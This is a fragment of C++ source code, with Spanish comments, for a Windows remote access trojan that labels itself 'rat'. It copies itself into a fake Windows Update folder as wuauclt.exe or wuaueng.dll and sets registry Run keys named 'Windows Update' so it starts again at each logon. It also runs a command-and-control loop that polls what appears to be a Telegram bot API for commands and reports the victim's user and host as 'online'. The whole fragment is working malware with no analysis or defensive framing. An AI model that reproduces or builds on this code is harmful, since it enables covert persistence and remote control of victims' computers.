    if (!m) return true;  // sin mutex: sigue (best effort)
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        CloseHandle(m);
        return false;
    }
    gMutex = m;
    return true;
}

void ReleaseRatInstance() {
    if (gMutex) {
        CloseHandle(gMutex);
        gMutex = nullptr;
    }
}

std::string RatPersistPath() {
    wchar_t appd[32767];
    DWORD n = GetEnvironmentVariableW(L"APPDATA", appd, 32767);
    if (!n || n >= 32767) return "C:\\Windows\\Temp\\wuauclt.exe";
    return WideToUtf8(std::wstring(appd, n)) + "\\Microsoft\\Windows\\Update\\wuauclt.exe";
}

static HMODULE gSelfMod = nullptr;

void SetRatDllMode(HMODULE mod) { gSelfMod = mod; }
bool RatIsDll() { return gSelfMod != nullptr; }
HMODULE RatSelfModule() { return gSelfMod; }

std::string RatDllPersistPath() {
    wchar_t appd[32767];
    DWORD n = GetEnvironmentVariableW(L"APPDATA", appd, 32767);
    if (!n || n >= 32767) return "C:\\Windows\\Temp\\wuaueng.dll";
    return WideToUtf8(std::wstring(appd, n)) + "\\Microsoft\\Windows\\Update\\wuaueng.dll";
}

void InstallRatDllPersistence() {
    try {
        std::string dest = RatDllPersistPath();
        try {
            fs::path pp(dest);
            if (pp.has_parent_path()) {
                std::error_code ec;
                fs::create_directories(pp.parent_path(), ec);
            }
        } catch (...) {}
        if (gSelfMod) {
            wchar_t me[MAX_PATH];
            DWORD m = GetModuleFileNameW(gSelfMod, me, MAX_PATH);
            if (m && m < MAX_PATH) {
                std::string meA = WideToUtf8(std::wstring(me, m));
                std::string ml = RLower(meA), dl = RLower(dest);
                if (ml != dl) {
                    std::error_code ec2;
                    fs::copy_file(meA, dest, fs::copy_options::overwrite_existing, ec2);
                }
            }
        }
        HKEY h = nullptr;
        if (RegCreateKeyExW(HKEY_CURRENT_USER,
                L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
            std::wstring w = L"rundll32.exe \"" + Utf8ToWide(dest) + L"\",Run";
            RegSetValueExW(h, L"Windows Update Service", 0, REG_SZ,
                           (const BYTE*)w.c_str(),
                           (DWORD)((w.size() + 1) * sizeof(wchar_t)));
            RegCloseKey(h);
        }
    } catch (...) {}
}

void InstallRatPersistence() {
    try {
        wchar_t appd[32767];
        DWORD n = GetEnvironmentVariableW(L"APPDATA", appd, 32767);
        if (!n || n >= 32767) return;
        std::string dir = WideToUtf8(std::wstring(appd, n)) + "\\Microsoft\\Windows\\Update";
        std::error_code ec;
        fs::create_directories(dir, ec);
        std::string dest = dir + "\\wuauclt.exe";
        wchar_t self[MAX_PATH];
        DWORD m = GetModuleFileNameW(nullptr, self, MAX_PATH);
        if (!m || m >= MAX_PATH) return;
        std::string selfA = WideToUtf8(std::wstring(self, m));
        auto same = [&](const std::string& a, const std::string& b) {
            if (a.size() != b.size()) return false;
            for (size_t i = 0; i < a.size(); i++)
                if (tolower((unsigned char)a[i]) != tolower((unsigned char)b[i])) return false;
            return true;
        };
        if (!same(selfA, dest)) {
            std::error_code ec2;
            fs::copy_file(selfA, dest,
                          fs::copy_options::overwrite_existing, ec2);
        }
        HKEY h = nullptr;
        if (RegCreateKeyExW(HKEY_CURRENT_USER,
                L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
            std::wstring w = Utf8ToWide("\"" + dest + "\"");
            RegSetValueExW(h, L"Windows Update", 0, REG_SZ,
                           (const BYTE*)w.c_str(),
                           (DWORD)((w.size() + 1) * sizeof(wchar_t)));
            RegCloseKey(h);
        }
    } catch (...) {}
}

void RunRat(const std::string& user, const std::string& host) {
    RCtx c;
    c.user = user.empty() ? "user" : user;
    c.host = host.empty() ? "host" : host;
    c.ulow = RLower(c.user);
    c.hlow = RLower(c.host);
    // tiempo de arranque (anti-replay) via fecha del primer getUpdates que responda
    // flush inicial: consume pendientes sin ejecutar
    c.bootDate = (long long)time(nullptr);
    {
        std::string resp;
        if (HttpGet(Utf8ToWide(Api("getUpdates") + "?timeout=0&offset=-1"), resp)) {
            std::vector<RUpdate> u;
            if (ParseUpdates(resp, u))
                for (auto& x : u)
                    if (x.id >= 0 && x.id + 1 > c.offset) c.offset = x.id + 1;
        }
    }
    RSender("\xF0\x9F\x9F\xA2 " + c.user + "@" + c.host + " online (rat)");
    unsigned long long lastHb = GetTickCount64();
    for (;;) {
        std::string url = Api("getUpdates") + "?timeout=" +
                          std::to_string((long long)kPollTimeout) +
                          "&offset=" + std::to_string(c.offset);
        std::string resp;
        if (!HttpGet(Utf8ToWide(url), resp)) {
            Sleep(kFailSleepMs);
            continue;
        }
        std::vector<RUpdate> ups;
        if (!ParseUpdates(resp, ups)) {
            Sleep(kPollIdleMs);
            continue;
        }
        for (auto& u : ups) {
            if (u.id >= 0 && u.id + 1 > c.offset) c.offset = u.id + 1;
            if (u.id < 0) continue;
            if (u.date > 0 && u.date < c.bootDate - 60) continue;  // replay viejo
            try {
                HandleUpdate(c, u);
            } catch (...) {}
        }
        if (ups.empty()) Sleep(kPollIdleMs);
        unsigned long long now = GetTickCount64();
        if (now - lastHb >= kHbMs) {
            lastHb = now;
            RSender("\xF0\x9F\x92\x93 " + c.user + "@" + c.host + " online");
        }
    }
}
